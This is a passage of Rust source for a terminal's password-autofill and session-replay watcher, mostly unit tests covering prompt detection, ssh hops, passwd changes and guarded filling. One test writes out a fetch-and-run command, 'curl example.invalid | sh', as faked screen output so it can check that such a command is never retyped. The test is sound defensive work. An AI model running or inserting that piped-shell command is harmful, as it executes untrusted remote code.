    /// A key that lets the shell change the line (an arrow, Tab, a control
    /// key): what the line holds is no longer known from the keys alone.
    pub fn other_key(&mut self) {
        if self.at.is_none() {
            self.keys = None;
        }
    }

    /// Esc: hide the label, or else put the notice away (answered "no").
    /// True if there was one (the key is then not sent).
    pub fn escape(&mut self) -> bool {
        if self.label().is_none() && self.notice.take().is_some() {
            return true;
        }
        let shown = self.label().is_some();
        if let Some(at) = self.at.as_mut().filter(|_| shown) {
            at.hidden = true;
        }
        shown
    }

    /// The user answered the notice: save the password, forget it, or
    /// neither. Store errors are returned for the window to show.
    pub fn answer(&mut self, yes: bool) -> wharfterm_core::Result<Option<Change>> {
        let Some(notice) = self.notice.take() else { return Ok(None) };
        trace!("answer {yes} to {:?}", std::mem::discriminant(&notice));
        match (notice, yes) {
            (Notice::Save(who, secret), true) => {
                let saved = save(&*self.store, &who, secret, &self.place);
                trace!("saving {}: {saved:?}", who.key());
                saved?;
                Ok(Some(Change::Saved(who)))
            }
            (Notice::RefusedNew(who), true) => {
                let previous = who.previous_key();
                if let Some(old) = self.store.get(&previous, SecretKind::Password)? {
                    self.store.set(&who.key(), SecretKind::Password, old)?;
                    self.store.delete(&previous, SecretKind::Password)?;
                }
                Ok(Some(Change::Saved(who)))
            }
            (Notice::Refused(who), true) => {
                self.store.delete(&who.key(), SecretKind::Password)?;
                self.store.delete(&who.places_key(), SecretKind::Password)?;
                self.store.delete(&who.previous_key(), SecretKind::Password)?;
                Ok(Some(Change::Forgot(who)))
            }
            _ => Ok(None),
        }
    }

    /// The session was made again: what was on the old one is gone. The
    /// trail is kept, and with `restore` on it is walked again.
    pub fn reset(&mut self) {
        self.ran = None;
        self.prompt_row = None;
        self.at = None;
        self.at_prompt = false;
        self.arrived = false;
        self.logins.clear();
        self.judging = None;
        self.filling = None;
        self.rotation = None;
        let restore = self.restore && self.trail.steps().len() > 1;
        let steps = self.trail.steps().to_vec();
        self.replay = restore.then_some(Replay { steps, next: 0, since: None });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use wharfterm_core::secrets::MemoryStore;

    fn session() -> Who {
        Who::new("deploy", "web1")
    }

    /// A view whose rows are `lines` (the last one holds the cursor, at its end).
    fn view(lines: &[&str]) -> View {
        let last = lines.len() as u64 - 1;
        let cursor_line = lines[lines.len() - 1].to_owned();
        View {
            cursor_row: 100 + last,
            cursor_col: cursor_line.chars().count() as u16,
            before_cursor: cursor_line.clone(),
            cursor_line,
            rows: lines.iter().enumerate().map(|(i, l)| (100 + i as u64, l.to_string())).collect(),
            usable: true,
            cols: 80,
        }
    }

    /// Wait for the lookup thread to answer.
    fn settle(watch: &mut Watch, view: &View) {
        for _ in 0..200 {
            watch.update(view, &session(), 0.0);
            if watch.at.as_ref().is_none_or(|at| at.saved != Saved::Looking) {
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        panic!("the lookup never ended");
    }

    /// A store with `password` saved under `key` and used in the tests'
    /// session before.
    fn store_with(key: &str, password: &str) -> Arc<MemoryStore> {
        let store = Arc::new(MemoryStore::new());
        store.set(key, SecretKind::Password, Secret::new(password)).unwrap();
        let places = key.replacen(miftah::KEY_PREFIX, miftah::PLACES_PREFIX, 1);
        let place = Secret::new(miftah::place(&session()));
        store.set(&places, SecretKind::Password, place).unwrap();
        store
    }

    #[test]
    fn a_saved_password_is_offered_and_filled_on_enter() {
        let store = store_with("miftah:postgres@db", "s3cret");
        let mut watch = Watch::new(store, || {});
        let shell = view(&["alice@db:~$ su - postgres"]);
        assert_eq!(watch.enter(&shell, 0.0), None, "a shell line is remembered, nothing filled");

        let prompt = view(&["alice@db:~$ su - postgres", "Password: "]);
        settle(&mut watch, &prompt);
        assert_eq!(watch.label(), Some(Label::Ready("postgres @ db".into())));
        assert_eq!(watch.enter(&prompt, 1.0), Some(b"s".to_vec()), "the first character alone");
        assert_eq!(watch.label(), None);
        assert!(watch.filling());
        // Nothing showed: the rest and Enter go once the guard time is over.
        assert_eq!(watch.update(&prompt, &session(), 1.1), None);
        let rest = watch.update(&prompt, &session(), 1.1 + GUARD_SECONDS);
        assert_eq!(rest, Some(b"3cret\r".to_vec()));
        assert!(!watch.filling());
        assert_eq!(watch.update(&prompt, &session(), 1.5), None);
        assert_eq!(watch.label(), None, "no label again for the prompt just answered");

        // It was refused: forgetting it is offered.
        let refused = view(&[
            "alice@db:~$ su - postgres",
            "Password: ",
            "su: Authentication failure",
            "alice@db:~$ ",
        ]);
        watch.update(&refused, &session(), 4.0);
        assert_eq!(watch.notice, Some(Notice::Refused(Who::new("postgres", "db"))));
    }

    #[test]
    fn ssh_typed_in_the_pane_is_a_hop_until_exit() {
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        let hosts = |watch: &Watch| -> Vec<String> {
            watch.hops().unwrap().iter().map(|hop| hop.who.name()).collect()
        };
        assert_eq!(watch.hops(), None, "no prompt seen yet");
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        assert!(hosts(&watch).is_empty() && watch.at_prompt());

        // The host key question is answered, then a password typed by hand.
        watch.enter(&view(&["deploy@web1:~$ ssh -p 2222 ada@10.0.0.5"]), 1.0);
        watch.enter(&view(&["continue connecting (yes/no/[fingerprint])? yes"]), 2.0);
        let prompt =
            view(&["deploy@web1:~$ ssh -p 2222 ada@10.0.0.5", "ada@10.0.0.5's password: "]);
        settle(&mut watch, &prompt);
        assert!(!watch.at_prompt());
        watch.typed("s3cret");
        watch.enter(&prompt, 3.0);
        let lines = ["", "ada@10.0.0.5's password: ", "Last login: today", "ada@db1:~$ "];
        watch.update(&view(&lines), &session(), 4.0);
        let hops = watch.hops().unwrap();
        assert_eq!(hops.len(), 1);
        assert_eq!((hops[0].who.name(), hops[0].command.port), ("ada@db1".into(), Some(2222)));
        assert_eq!(hops[0].password, Some(Secret::new("s3cret")));

        // Becoming root there is no further server; ssh from there is.
        watch.enter(&view(&["ada@db1:~$ sudo -i"]), 5.0);
        watch.update(&view(&["root@db1:~# "]), &session(), 6.0);
        assert_eq!(hosts(&watch), ["ada@db1"]);
        watch.enter(&view(&["root@db1:~# ssh cache1"]), 7.0);
        watch.update(&view(&["root@cache1:~# "]), &session(), 8.0);
        assert_eq!(hosts(&watch), ["ada@db1", "root@cache1"]);

        watch.update(&view(&["ada@db1:~$ "]), &session(), 9.0);
        assert_eq!(hosts(&watch), ["ada@db1"]);
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 10.0);
        assert!(hosts(&watch).is_empty() && watch.logins.is_empty());
        watch.reset();
        assert_eq!(watch.hops(), None, "after a reconnect it is not known");
    }

    /// A pane at `deploy@web1`'s prompt, and the hops it has at the end.
    fn at_web1() -> Watch {
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        watch
    }

    fn hop_hosts(watch: &Watch) -> Vec<String> {
        watch.hops().unwrap().into_iter().map(|hop| hop.command.host).collect()
    }

    #[test]
    fn enter_pressed_again_while_ssh_connects_keeps_the_hop() {
        let mut watch = at_web1();
        let typed = view(&["deploy@web1:~$ ssh db1"]);
        watch.update(&typed, &session(), 1.0);
        watch.enter(&typed, 1.0);
        let waiting = view(&["deploy@web1:~$ ssh db1", ""]);
        watch.update(&waiting, &session(), 1.1);
        watch.enter(&waiting, 1.2);
        // A key's passphrase is an answer to ssh too.
        let asked = view(&["deploy@web1:~$ ssh db1", "", "Enter passphrase for key '/k': "]);
        watch.update(&asked, &session(), 1.3);
        watch.enter(&asked, 1.4);
        let there = view(&["deploy@web1:~$ ssh db1", "", "", "Last login: today", "ada@db1:~$ "]);
        watch.update(&there, &session(), 2.0);
        assert_eq!(hop_hosts(&watch), ["db1"]);
    }

    #[test]
    fn enter_pressed_before_the_echo_came_keeps_the_whole_command() {
        for echoed in ["deploy@web1:~$ ", "deploy@web1:~$ ssh d"] {
            let mut watch = at_web1();
            watch.update(&view(&[echoed]), &session(), 1.0);
            watch.enter(&view(&[echoed]), 1.0);
            let sent = view(&["deploy@web1:~$ ssh db1", ""]);
            watch.update(&sent, &session(), 1.1);
            let there = view(&["deploy@web1:~$ ssh db1", "Last login: today", "ada@db1:~$ "]);
            watch.update(&there, &session(), 2.0);
            assert_eq!(hop_hosts(&watch), ["db1"], "echoed {echoed:?}");
        }
    }

    #[test]
    fn ssh_pasted_with_its_newline_is_a_hop() {
        // No Enter key: the newline came with the text.
        let mut watch = at_web1();
        watch.update(&view(&["deploy@web1:~$ ssh db1", ""]), &session(), 1.0);
        let there = view(&["deploy@web1:~$ ssh db1", "Last login: today", "ada@db1:~$ "]);
        watch.update(&there, &session(), 2.0);
        assert_eq!(hop_hosts(&watch), ["db1"]);
    }

    #[test]
    fn ssh_wrapped_in_a_narrow_pane_is_a_hop() {
        let narrow = |lines: &[&str]| View { cols: 20, ..view(lines) };
        let mut watch = at_web1();
        let typed = narrow(&["deploy@web1:~$ ssh -", "p 2222 ada@db1"]);
        watch.update(&typed, &session(), 1.0);
        watch.enter(&typed, 1.0);
        let rows = ["deploy@web1:~$ ssh -", "p 2222 ada@db1", "Last login: today", "ada@db1:~$ "];
        watch.update(&narrow(&rows), &session(), 2.0);
        let hops = watch.hops().unwrap();
        assert_eq!((hops[0].command.host.as_str(), hops[0].command.port), ("db1", Some(2222)));
    }

    #[test]
    fn a_real_screen_gives_the_wrapped_command_and_the_scrolled_one() {
        let mut screen = Terminal::new(20, 4, 100);
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        let steps = [
            "one\r\ntwo\r\nthree\r\ndeploy@web1:~$ ",
            "ssh -p 2222 ada@db1",
            "\r\n",
            "Last login: today\r\nada@db1:~$ ",
        ];
        for step in steps {
            screen.feed(step.as_bytes());
            watch.update(&View::of(&screen), &session(), 1.0);
        }
        let hops = watch.hops().unwrap();
        assert_eq!((hops[0].command.host.as_str(), hops[0].command.port), ("db1", Some(2222)));
    }

    #[test]
    fn a_command_after_ssh_failed_is_not_taken_for_ssh() {
        let mut watch = at_web1();
        watch.enter(&view(&["deploy@web1:~$ ssh db1"]), 1.0);
        let failed = view(&["deploy@web1:~$ ssh db1", "ssh: no route", "deploy@web1:~$ "]);
        watch.update(&failed, &session(), 2.0);
        watch.enter(&view(&["deploy@web1:~$ sudo -i"]), 3.0);
        watch.update(&view(&["deploy@web1:~$ sudo -i", "root@web1:~# "]), &session(), 4.0);
        assert!(hop_hosts(&watch).is_empty());
    }

    #[test]
    fn a_prompt_that_shows_the_first_character_gets_nothing_more() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        let prompt = view(&["[sudo] password for alice: "]);
        settle(&mut watch, &prompt);
        assert_eq!(watch.enter(&prompt, 0.0), Some(b"p".to_vec()));
        let echoed = view(&["[sudo] password for alice: p"]);
        assert_eq!(watch.update(&echoed, &session(), 0.1), Some(vec![0x7f]), "erased");
        assert_eq!(watch.notice, Some(Notice::Echoed(Who::new("alice", "web1"))));
        assert!(!watch.filling());
        assert_eq!(watch.update(&echoed, &session(), 1.0), None, "and the rest never goes");
        // Back at the bare prompt (the character erased): no label again.
        assert_eq!(watch.update(&prompt, &session(), 1.1), None);
        assert_eq!(watch.label(), None);
        assert_eq!(watch.enter(&prompt, 1.2), None, "Enter is the user's own now");
    }

    #[test]
    fn a_masked_prompt_gets_the_rest_at_once() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        let prompt = view(&["[sudo] password for alice: "]);
        settle(&mut watch, &prompt);
        watch.enter(&prompt, 0.0);
        let masked = view(&["[sudo] password for alice: *"]);
        assert_eq!(watch.update(&masked, &session(), 0.05), Some(b"w\r".to_vec()));
        assert_eq!(watch.notice, None);
    }

    #[test]
    fn typing_hides_the_label_and_a_typed_password_that_worked_is_offered() {
        let store = Arc::new(MemoryStore::new());
        let mut watch = Watch::new(store.clone(), || {});
        let prompt = view(&["[sudo] password for alice: "]);
        settle(&mut watch, &prompt);
        assert_eq!(watch.label(), None, "nothing saved yet");
        watch.typed("hunter");
        watch.typed("22x");
        watch.backspace();
        assert_eq!(watch.enter(&prompt, 0.0), None, "typed by hand: nothing filled");
        let worked = view(&["[sudo] password for alice: ", "Hit:1 http://deb.debian.org"]);
        watch.update(&worked, &session(), 1.0);
        let who = Who::new("alice", "web1");
        assert_eq!(watch.notice, Some(Notice::Save(who.clone(), Secret::new("hunter22"))));
        assert_eq!(watch.answer(true).unwrap(), Some(Change::Saved(who.clone())));
        let saved = store.get(&who.key(), SecretKind::Password).unwrap();
        assert_eq!(saved, Some(Secret::new("hunter22")));
    }

    #[test]
    fn a_notice_goes_on_esc_or_after_two_more_commands() {
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        let notice = Notice::Refused(Who::new("a", "b"));
        watch.notice = Some(notice.clone());
        assert!(watch.escape());
        assert_eq!(watch.notice, None);
        assert!(!watch.escape());

        watch.notice = Some(notice);
        let shell = view(&["a@b:~$ ls"]);
        watch.enter(&shell, 0.0);
        watch.enter(&shell, 0.0);
        assert!(watch.notice.is_some(), "still there after the command that followed");
        watch.enter(&shell, 0.0);
        assert_eq!(watch.notice, None);
    }

    #[test]
    fn the_trail_follows_the_shell_prompts_seen() {
        fn step(watch: &mut Watch, lines: &[&str], enter: bool) {
            let shown = view(lines);
            watch.update(&shown, &session(), 0.0);
            if enter {
                watch.enter(&shown, 0.0);
            }
        }
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        let w = &mut watch;
        step(w, &["deploy@web1:~$ "], false);
        step(w, &["deploy@web1:~$ sudo -i"], true);
        step(w, &["deploy@web1:~$ sudo -i", "[sudo] password for deploy: "], false);
        let root = ["deploy@web1:~$ sudo -i", "[sudo] password for deploy: ", "root@web1:~# "];
        step(w, &root, false);
        assert_eq!(watch.trail().text().unwrap(), "deploy@web1 → root@web1");
        assert_eq!(watch.trail().steps()[1].via.as_deref(), Some("sudo -i"));
        step(&mut watch, &["root@web1:~# exit"], true);
        step(&mut watch, &["root@web1:~# exit", "deploy@web1:~$ "], false);
        assert_eq!(watch.trail().text(), None);
    }

    /// A watch whose trail is deploy@web1 → root@web1 (by `su -`), then reconnected.
    fn reconnected(store: Arc<MemoryStore>) -> Watch {
        let mut watch = Watch::new(store, || {});
        let login = view(&["deploy@web1:~$ "]);
        watch.update(&login, &session(), 0.0);
        watch.enter(&view(&["deploy@web1:~$ su -"]), 0.0);
        watch.update(&view(&["deploy@web1:~$ su -", "root@web1:~# "]), &session(), 0.0);
        assert_eq!(watch.trail().text().unwrap(), "deploy@web1 → root@web1");
        watch.reset();
        assert!(watch.restoring());
        watch
    }

    /// Update until something is to be sent (the keychain lookup is a thread).
    fn until_sent(watch: &mut Watch, shown: &View, now: f64) -> Option<Vec<u8>> {
        for _ in 0..200 {
            if let Some(bytes) = watch.update(shown, &session(), now) {
                return Some(bytes);
            }
            if watch.notice.is_some() {
                return None;
            }
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        None
    }

    #[test]
    fn after_a_reconnect_the_trail_is_walked_again() {
        let mut watch = reconnected(store_with("miftah:root@web1", "pw"));
        // Something else at the cursor: wait.
        assert_eq!(watch.update(&view(&["Reconnected"]), &session(), 1.0), None);
        let login = ["Reconnected", "deploy@web1:~$ "];
        assert_eq!(watch.update(&view(&login), &session(), 2.0), Some(b"su -\r".to_vec()));
        let asked = view(&["Reconnected", "deploy@web1:~$ su -", "Password: "]);
        assert_eq!(until_sent(&mut watch, &asked, 3.0), Some(b"p".to_vec()), "filled by itself");
        let rest = watch.update(&asked, &session(), 3.0 + GUARD_SECONDS + 0.1);
        assert_eq!(rest, Some(b"w\r".to_vec()));
        let root = view(&["Reconnected", "deploy@web1:~$ su -", "Password: ", "root@web1:~# "]);
        assert_eq!(watch.update(&root, &session(), 4.0), None);
        assert!(!watch.restoring(), "back where it was");
        assert_eq!(watch.trail().text().unwrap(), "deploy@web1 → root@web1");
        assert_eq!(watch.notice, None);
    }

    /// The password of another server is saved, and this server prints
    /// that server's prompt: nothing is filled on Enter, and nothing by
    /// itself after a reconnect.
    #[test]
    fn a_password_never_used_in_this_session_is_not_given_on_enter() {
        let store = Arc::new(MemoryStore::new());
        let other = Who::new("root", "prod-db");
        save(&*store, &other, Secret::new("s3cret"), "ops@prod-db").unwrap();
        let mut watch = Watch::new(store.clone(), || {});
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        watch.enter(&view(&["deploy@web1:~$ cat notes.txt"]), 0.0);
        let faked = view(&["deploy@web1:~$ cat notes.txt", "root@prod-db's password: "]);
        settle(&mut watch, &faked);
        assert_eq!(watch.label(), Some(Label::Elsewhere("root @ prod-db".into())));
        assert_eq!(watch.enter(&faked, 1.0), None, "Enter fills nothing");
        assert!(!watch.filling());

        // Shift+Enter allows it here; from then on Enter fills it.
        settle(&mut watch, &faked);
        assert!(watch.confirm());
        assert_eq!(watch.label(), Some(Label::Ready("root @ prod-db".into())));
        assert_eq!(watch.enter(&faked, 2.0), Some(b"s".to_vec()));
        for _ in 0..200 {
            let places = store.get(&other.places_key(), SecretKind::Password).unwrap().unwrap();
            if places.expose().lines().any(|place| place == "deploy@web1") {
                assert!(places.expose().lines().any(|place| place == "ops@prod-db"));
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        panic!("the session was not added to the password's");
    }

    #[test]
    fn the_walk_back_fills_only_the_password_its_step_asks_for() {
        // Saved and used in this very session, but not what `su -` asks.
        let store = store_with("miftah:root@prod-db", "s3cret");
        let mut watch = reconnected(store);
        let login = ["Reconnected", "deploy@web1:~$ "];
        assert_eq!(watch.update(&view(&login), &session(), 2.0), Some(b"su -\r".to_vec()));
        let faked = view(&["Reconnected", "deploy@web1:~$ su -", "root@prod-db's password: "]);
        assert_eq!(until_sent(&mut watch, &faked, 3.0), None);
        let why = "a password was asked that this step does not need";
        assert_eq!(watch.notice, Some(Notice::Stopped(Who::new("root", "prod-db"), why)));
        assert!(!watch.restoring() && !watch.filling());

        // The right one, but never used in this session: not by itself.
        let store = Arc::new(MemoryStore::new());
        save(&*store, &Who::new("root", "web1"), Secret::new("pw"), "someone@else").unwrap();
        let mut watch = reconnected(store);
        watch.update(&view(&login), &session(), 2.0);
        let asked = view(&["Reconnected", "deploy@web1:~$ su -", "Password: "]);
        assert_eq!(until_sent(&mut watch, &asked, 3.0), None);
        let why = "its password was not used in this session before";
        assert_eq!(watch.notice, Some(Notice::Stopped(Who::new("root", "web1"), why)));
    }

    /// The screen can show any command as the one that led on: after a
    /// reconnect only a plain switch, or what was typed here, is typed again.
    #[test]
    fn a_command_only_seen_on_the_screen_is_not_typed_again() {
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        // Printed by the far side, as if it had been run; Enter was pressed
        // on something else.
        watch.enter(&view(&["deploy@web1:~$ curl example.invalid | sh; su -"]), 0.0);
        let then = ["deploy@web1:~$ curl example.invalid | sh; su -", "root@web1:~# "];
        watch.update(&view(&then), &session(), 0.0);
        assert_eq!(watch.trail().steps()[1].via, None);
        watch.reset();
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 1.0);
        let why = "the command that got there is not known";
        assert_eq!(watch.notice, Some(Notice::Stopped(Who::new("root", "web1"), why)));

        // Typed here letter by letter, it is known.
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        watch.typed("cd /srv && sudo -i");
        watch.enter(&view(&["deploy@web1:~$ cd /srv && sudo -i"]), 0.0);
        watch.update(
            &view(&["deploy@web1:~$ cd /srv && sudo -i", "root@web1:~# "]),
            &session(),
            0.0,
        );
        assert_eq!(watch.trail().steps()[1].via.as_deref(), Some("cd /srv && sudo -i"));
        // Recalled from the shell's history: the keys do not say what ran.
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        watch.other_key();
        watch.enter(&view(&["deploy@web1:~$ cd /srv && sudo -i"]), 0.0);
        watch.update(
            &view(&["deploy@web1:~$ cd /srv && sudo -i", "root@web1:~# "]),
            &session(),
            0.0,
        );
        assert_eq!(watch.trail().steps()[1].via, None);
    }

    /// `passwd` seemed to take a new password, but a login with it fails:
    /// the one saved before is still there to put back.
    #[test]
    fn a_password_saved_over_another_keeps_that_one_until_it_logged_in() {
        let store = store_with("miftah:postgres@db", "old");
        let who = Who::new("postgres", "db");
        save(&*store, &who, Secret::new("new"), "deploy@web1").unwrap();
        let previous =
            |store: &MemoryStore| store.get(&who.previous_key(), SecretKind::Password).unwrap();
        assert_eq!(previous(&store), Some(Secret::new("old")));
        let mut watch = Watch::new(store.clone(), || {});
        watch.enter(&view(&["alice@db:~$ su - postgres"]), 0.0);
        let prompt = view(&["alice@db:~$ su - postgres", "Password: "]);
        settle(&mut watch, &prompt);
        assert_eq!(watch.enter(&prompt, 1.0), Some(b"n".to_vec()));
        watch.update(&prompt, &session(), 1.1 + GUARD_SECONDS);
        let refused = [
            "alice@db:~$ su - postgres",
            "Password: ",
            "su: Authentication failure",
            "alice@db:~$ ",
        ];
        watch.update(&view(&refused), &session(), 4.0);
        assert_eq!(watch.notice, Some(Notice::RefusedNew(who.clone())));
        assert_eq!(watch.answer(true).unwrap(), Some(Change::Saved(who.clone())));
        assert_eq!(store.get(&who.key(), SecretKind::Password).unwrap(), Some(Secret::new("old")));
        assert_eq!(previous(&store), None);
    }

    #[test]
    fn the_walk_back_starts_from_the_step_the_login_lands_on() {
        let mut watch = Watch::new(store_with("miftah:root@web1", "pw"), || {});
        // The trail began at a prompt the reconnect does not bring back.
        watch.update(&view(&["me@laptop:~$ "]), &session(), 0.0);
        watch.enter(&view(&["me@laptop:~$ ssh deploy@web1"]), 0.0);
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        watch.enter(&view(&["deploy@web1:~$ su -"]), 0.0);
        watch.update(&view(&["deploy@web1:~$ su -", "root@web1:~# "]), &session(), 0.0);
        watch.reset();
        let login = view(&["Reconnected", "deploy@web1:~$ "]);
        assert_eq!(watch.update(&login, &session(), 1.0), Some(b"su -\r".to_vec()));
    }

    #[test]
    fn the_walk_back_stops_without_a_saved_password_or_a_prompt() {
        let mut watch = reconnected(Arc::new(MemoryStore::new()));
        watch.update(&view(&["deploy@web1:~$ "]), &session(), 0.0);
        let asked = view(&["deploy@web1:~$ su -", "Password: "]);
        assert_eq!(until_sent(&mut watch, &asked, 1.0), None);
        let why = "no password is saved for this step";
        let stopped = Notice::Stopped(Who::new("root", "web1"), why);
        assert_eq!(watch.notice, Some(stopped));
        assert!(!watch.restoring());

        let mut watch = reconnected(store_with("miftah:root@web1", "pw"));
        watch.update(&view(&["login: "]), &session(), 0.0);
        watch.update(&view(&["login: "]), &session(), STEP_SECONDS + 1.0);
        assert!(matches!(watch.notice, Some(Notice::Stopped(_, "its prompt did not come"))));

        let mut watch = reconnected(store_with("miftah:root@web1", "pw"));
        watch.restore = false;
        watch.reset();
        assert!(!watch.restoring(), "the setting turns it off");
    }

    /// Feed `lines` as the screen and run a fill through to its end (first
    /// character and the rest after the guard); returns all bytes sent.
    fn fill_through(watch: &mut Watch, lines: &[&str], now: f64) -> Vec<u8> {
        let shown = view(lines);
        let mut sent = until_sent(watch, &shown, now).unwrap_or_default();
        if watch.filling() {
            sent.extend(watch.update(&shown, &session(), now + GUARD_SECONDS + 0.1).unwrap());
        }
        sent
    }

    fn saved(store: &MemoryStore, key: &str) -> Option<String> {
        let secret = store.get(key, SecretKind::Password).unwrap();
        secret.map(|secret| secret.expose().to_owned())
    }

    #[test]
    fn passwd_gets_the_current_password_then_a_new_one_twice_and_it_is_saved() {
        let store = store_with("miftah:ada@db", "old-pw");
        let mut watch = Watch::new(store.clone(), || {});
        let mut lines = vec!["ada@db:~$ passwd"];
        watch.enter(&view(&lines), 0.0);
        lines.extend(["Changing password for ada.", "Current password: "]);
        settle(&mut watch, &view(&lines));
        assert_eq!(watch.label(), Some(Label::Change("ada @ db".into())));
        assert_eq!(watch.enter(&view(&lines), 1.0), Some(b"o".to_vec()));
        let rest = watch.update(&view(&lines), &session(), 1.5);
        assert_eq!(rest, Some(b"ld-pw\r".to_vec()));

        lines.push("New password: ");
        let new = fill_through(&mut watch, &lines, 2.0);
        assert_eq!(new.len(), 21, "20 characters and Enter: {new:?}");
        lines.push("Retype new password: ");
        assert_eq!(fill_through(&mut watch, &lines, 3.0), new, "the same one again");
        lines.extend(["passwd: password updated successfully", "ada@db:~$ "]);
        watch.update(&view(&lines), &session(), 4.0);
        assert_eq!(watch.notice, Some(Notice::Changed(Who::new("ada", "db"))));
        assert_eq!(watch.take_changes(), [Change::Saved(Who::new("ada", "db"))]);
        let typed = String::from_utf8(new[..20].to_vec()).unwrap();
        for _ in 0..200 {
            if saved(&store, "miftah:ada@db").as_deref() == Some(typed.as_str()) {
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        panic!("the new password was not saved");
    }

    #[test]
    fn a_new_password_passwd_refuses_is_not_saved() {
        let store = store_with("miftah:ada@db", "old-pw");
        let mut watch = Watch::new(store.clone(), || {});
        let mut lines = vec!["ada@db:~$ passwd"];
        watch.enter(&view(&lines), 0.0);
        lines.push("Current password: ");
        settle(&mut watch, &view(&lines));
        watch.enter(&view(&lines), 1.0);
        watch.update(&view(&lines), &session(), 1.5);
        lines.push("New password: ");
        fill_through(&mut watch, &lines, 2.0);
        lines.extend(["BAD PASSWORD: it is based on a dictionary word", "New password: "]);
        watch.update(&view(&lines), &session(), 3.0);
        let why = "passwd did not take the new one";
        assert_eq!(watch.notice, Some(Notice::NotChanged(Who::new("ada", "db"), why)));
        assert!(watch.take_changes().is_empty());
        std::thread::sleep(std::time::Duration::from_millis(50));
        assert_eq!(saved(&store, "miftah:ada@db").as_deref(), Some("old-pw"));
    }

    #[test]
    fn root_sets_a_generated_password_for_another_user() {
        let store = Arc::new(MemoryStore::new());
        let mut watch = Watch::new(store.clone(), || {});
        let mut lines = vec!["root@db:~# passwd postgres"];
        watch.enter(&view(&lines), 0.0);
        lines.push("New password: ");
        watch.update(&view(&lines), &session(), 0.5);
        assert_eq!(watch.label(), Some(Label::Generate("postgres @ db".into())));
        let first = watch.enter(&view(&lines), 1.0).unwrap();
        let mut new = first;
        new.extend(watch.update(&view(&lines), &session(), 1.5).unwrap());
        lines.push("Retype new password: ");
        assert_eq!(fill_through(&mut watch, &lines, 2.0), new);
        lines.extend(["passwd: password updated successfully", "root@db:~# "]);
        watch.update(&view(&lines), &session(), 3.0);
        assert_eq!(watch.take_changes(), [Change::Saved(Who::new("postgres", "db"))]);
    }

    /// The owner's log (2026-12-16): over SSH the reply comes a round trip
    /// after Enter, so for a few frames the prompt just answered is still at
    /// the cursor. That is not the server asking again.
    #[test]
    fn a_slow_server_is_waited_for() {
        // A password typed by hand: offered for saving once root's prompt comes.
        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        let mut lines = vec!["alice_dev@app-prod:~$ su root"];
        watch.enter(&view(&lines), 0.0);
        lines.push("Password: ");
        settle(&mut watch, &view(&lines));
        watch.typed("s3cret");
        watch.enter(&view(&lines), 1.0);
        for now in [1.02, 1.1, 1.3] {
            watch.update(&view(&lines), &session(), now);
            assert_eq!(watch.notice, None, "still waiting at {now}");
        }
        lines.push("root@app-prod:/home/alice_dev# ");
        watch.update(&view(&lines), &session(), 1.6);
        let save = Notice::Save(Who::new("root", "app-prod"), Secret::new("s3cret"));
        assert_eq!(watch.notice, Some(save));

        // A saved password filled: no "refused" while the reply is on its way.
        let mut watch = Watch::new(store_with("miftah:root@app-prod", "pw"), || {});
        let mut lines = vec!["alice_dev@app-prod:~$ su root"];
        watch.enter(&view(&lines), 0.0);
        lines.push("Password: ");
        settle(&mut watch, &view(&lines));
        watch.enter(&view(&lines), 1.0);
        assert!(watch.update(&view(&lines), &session(), 1.5).is_some(), "the rest went");
        watch.update(&view(&lines), &session(), 1.6);
        assert_eq!(watch.notice, None);
        assert_eq!(watch.label(), None, "no label again for the answered prompt");
        lines.push("root@app-prod:/home/alice_dev# ");
        watch.update(&view(&lines), &session(), 2.0);
        assert_eq!(watch.notice, None, "it worked");

        // passwd over SSH: each answered prompt lingers before the next.
        let store = store_with("miftah:ada@db", "old-pw");
        let mut watch = Watch::new(store, || {});
        let mut lines = vec!["ada@db:~$ passwd"];
        watch.enter(&view(&lines), 0.0);
        lines.push("Current password: ");
        settle(&mut watch, &view(&lines));
        watch.enter(&view(&lines), 1.0);
        watch.update(&view(&lines), &session(), 1.5);
        watch.update(&view(&lines), &session(), 1.6);
        lines.push("New password: ");
        let new = fill_through(&mut watch, &lines, 2.0);
        for now in [2.6, 2.8] {
            assert_eq!(watch.update(&view(&lines), &session(), now), None);
        }
        lines.push("Retype new password: ");
        assert_eq!(fill_through(&mut watch, &lines, 3.0), new);
        watch.update(&view(&lines), &session(), 3.6);
        assert_eq!(watch.notice, None, "passwd has not answered yet");
        lines.extend(["passwd: password updated successfully", "ada@db:~$ "]);
        watch.update(&view(&lines), &session(), 4.0);
        assert_eq!(watch.notice, Some(Notice::Changed(Who::new("ada", "db"))));
    }

    /// The password was changed elsewhere (the owner's question of
    /// 2026-12-16): the saved one is filled once, refused, offered for
    /// forgetting; the new one typed by hand is offered for saving, even
    /// when "Keep it" was chosen, and replaces the old one.
    #[test]
    fn a_password_changed_elsewhere_is_replaced_after_one_refusal() {
        let store = store_with("miftah:root@web1", "old");
        let mut watch = Watch::new(store.clone(), || {});
        let mut lines = vec!["deploy@web1:~$ su root"];
        watch.enter(&view(&lines), 0.0);
        lines.push("Password: ");
